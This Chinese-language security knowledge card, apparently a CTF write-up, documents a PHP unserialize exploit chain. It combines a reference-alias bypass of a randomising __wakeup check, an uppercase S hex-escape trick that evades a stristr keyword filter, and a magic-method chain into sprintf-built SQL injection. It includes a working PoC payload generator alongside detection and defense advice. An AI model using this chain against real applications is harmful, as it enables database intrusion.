---
id: web-php-deser-wakeup-reference-fake-equality-s-escape-set-sqli-chain
title: PHP 反序列化组合绕过：& 引用让 __wakeup 随机 md5 自比较恒真，S 十六进制转义隐藏属性名过关键字检查，__toString→__invoke→__call→__set 链入 sprintf SQL 注入
type: scenario
domain: web
path: web/php/deserialization
technique: php-unserialize-reference-wakeup-s-escape-set-sqli
tags:
- php
- deserialization
- pop-chain
- wakeup-bypass
- reference
- hex-escape
- filter-bypass
- sqli
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1110
  verified_at: '2026-12-13T03:25:18+08:00'
  notes: 已对照原文代码与全部12张图片核对：g1ft __wakeup 随机 md5 与 anff33 引用自比较、stristr anff33 拦截被大写 S 十六进制转义绕过、CNCS wakeup→cn55 tostring→cnSS invoke→g1ft call→lqs set→sprintf INSERT 注入链与原文 PoC 逐字一致；flag 值未入卡；脚本未本机复跑
url: /docs/web/php/deserialization/web-php-deser-wakeup-reference-fake-equality-s-escape-set-sqli-chain/
draft: false
kb_aliases:
- __wakeup 引用自比较绕过
- anff33 关键字绕过
- 大写 S 隐藏属性名
- __set SQL 注入链
- 反序列化魔术方法链 SQLi
---

## 一句话结论

当反序列化入口用 `stristr` 拦截私有属性名（如 `anff33`），且链上某个 `__wakeup` 会把属性重新赋成随机 md5、随后又要求它与另一属性全等时，可组合两招破局：序列化时令两属性成为引用别名（`$a = &$b`），使 `__wakeup` 的随机赋值同时作用于双方、自比较恒真；再把被禁属性名的首字符写成大写 `S` 字符串的十六进制转义（`\61`），让关键字扫描看不到原文而 `unserialize` 仍还原。之后按 `__wakeup` 字符串拼接 → `__toString` → `__invoke` → `__call` → `__set` 的魔术方法链把可控内容送进 `sprintf` 拼接的 SQL。

## 原理

- **引用让随机化失效**：`g1ft::__wakeup()` 把 `$this->yuuk1 = md5(随机数)`，`getG1ft()` 要求 `$this->yuuk1 === $this->anff33`。构造对象时写 `$this->anff33 = &$this->yuuk1`，序列化产生 `R` 引用；反序列化先恢复引用关系再执行 `__wakeup`，随机 md5 写入 yuuk1 的同时 anff33 读到同一 zval，比较永远成立。
- **S 转义隐藏属性名**：私有属性序列化为 `\0类名\0属性名`，`check()` 用 `stristr($data,"anff33")` 拦截。把该段 `s:12:"\0g1ft\0a…"` 改成大写 `S:12:"\0g1ft\0\61…"`：`\61` 解码为 `a`，长度仍按解码后的 12 字节计；传输文本中不再出现 `anff33` 字面量，检测通过。
- **魔术方法链**：`CNCS::__wakeup` 做字符串拼接触发 `cn55::__toString`（`$method()` 调用 `cnSS` 对象）→ `cnSS::__invoke` → `Tim1zh()` 执行 `$this->Sh1no->key($this->Hurrison)`；`Sh1no` 为无 `key` 方法的 `g1ft`，触发 `__call('key',[Hurrison])` → `getG1ft($args[0][1])`，把 `Hurrison[1]`（`lqs` 对象）当 `$key` 使用；条件成立后执行 `$key->slogan = $this->slogan`，对 `lqs` 赋值未知属性触发 `__set`。
- **SQL 注入 sink**：`lqs::__set($u,$slogan)` 用 `sprintf("INSERT INTO users (uname, slogan) VALUES ('%s','%s') ON DUPLICATE KEY UPDATE slogan='%s'", $u, $slogan, $slogan)` 直接拼 SQL；把 `g1ft->slogan` 设为含引号与注释符的载荷即注入。
- **为什么组合有效**：两处防御分别只针对「比较时机」与「字面量关键字」，没有约束序列化格式等价写法和引用语义，单独看都不完整，组合后同时失效。

## 触发条件

- 存在用户可控 `unserialize()`，且入口用字符串/正则黑名单检查序列化文本（尤其只查小写 `s:` 或直接 `stristr` 关键字）。
- 链上 `__wakeup` 会把某属性随机化，随后与另一属性做严格比较（`===`）。
- 存在从 `__toString`/`__call`/`__invoke`/`__set` 到 SQL 拼接等危险 sink 的魔术方法链。
- PHP 5/7/8 均可（依赖 `S` 转义与 `R` 引用语义）。

## 利用步骤

1. 审计得到链：`CNCS.__wakeup` 拼接触发 `cn55.__toString` → `cnSS.__invoke` → `g1ft.__call` → 引用自比较通过 → `lqs.__set` → `sprintf` SQL。
2. 构造对象：CNCS.CNSS=cn55；cn55.fan11spd=cnSS；cnSS.Sh1no=g1ft；cnSS.Hurrison[1]=lqs；g1ft.slogan=SQL 载荷；g1ft.anff33 与 g1ft.yuuk1 设为引用。
3. `serialize()` 后 URL 编码，把 `s:12:"%00g1ft%00a` 替换为 `S:12:"%00g1ft%00\61`，长度保持 12。
4. 提交 `slogan` 参数触发 `unserialize`，魔术链在反序列化/析构过程中走到 `__set`，SQL 载荷进入 INSERT 语句。
5. 用报错/时间盲注/联合查询确认注入；若入口还有 WAF，可继续对 SQL 关键字做等价改写。

## PoC

```php
class lqs { private $slogan; }
class g1ft {
    private $anff33; private $yuuk1; private $slogan;
    public function __construct(){ $this->slogan="'(select database())#"; $this->anff33 = &$this->yuuk1; }
}
class CNCS { public $CNSS; }
class cn55 { public $fan11spd; }
class cnSS { public $Sh1no; public $Hurrison; }
$a=new CNCS(); $b=new cn55(); $c=new cnSS(); $d=new g1ft(); $e=new lqs();
$a->CNSS=$b; $b->fan11spd=$c; $c->Sh1no=$d; $c->Hurrison[1]=$e;
$s=urlencode(serialize($a));
$s=str_replace("s%3A12%3A%22%00g1ft%00a","S%3A12%3A%22%00g1ft%00\\61",$s);
echo $s;
```

## 变体与关联

- 关联：[[web-php-deserialization-capital-s-hex-escape-regex-filter-bypass]]（S 转义隐藏路径字面量）、[[web-php-deserialization-laravel54-pendingbroadcast-faker-wakeup-reference-bypass]]（R 引用对冲 wakeup）、[[web-php-deserialization-destruct-set-tostring-get-isset-call-invoke-eval]]（同类魔术方法链）；本卡组合点为「引用自比较恒真 + S 转义隐藏私有属性名 + __set 拼 SQL」。
- 变体：`S` 转义可只换部分字符；`__wakeup` 随机化也可用先反序列化再写属性、或 `R` 引用写回等其它对冲方式。

## 检测与防御

- 检测：提交的序列化串含大写 `S:`、`\xx` 转义或 `R:`/`r:` 引用；属性名/路径关键字被拆分；`unserialize` 后出现异常 INSERT 语句。
- 防御：不要对不可信数据 `unserialize`（用 JSON）；必须用时使用 `allowed_classes` 白名单并解析结构做校验，不要依赖正则/`stristr` 字面量黑名单；SQL 使用参数化查询。
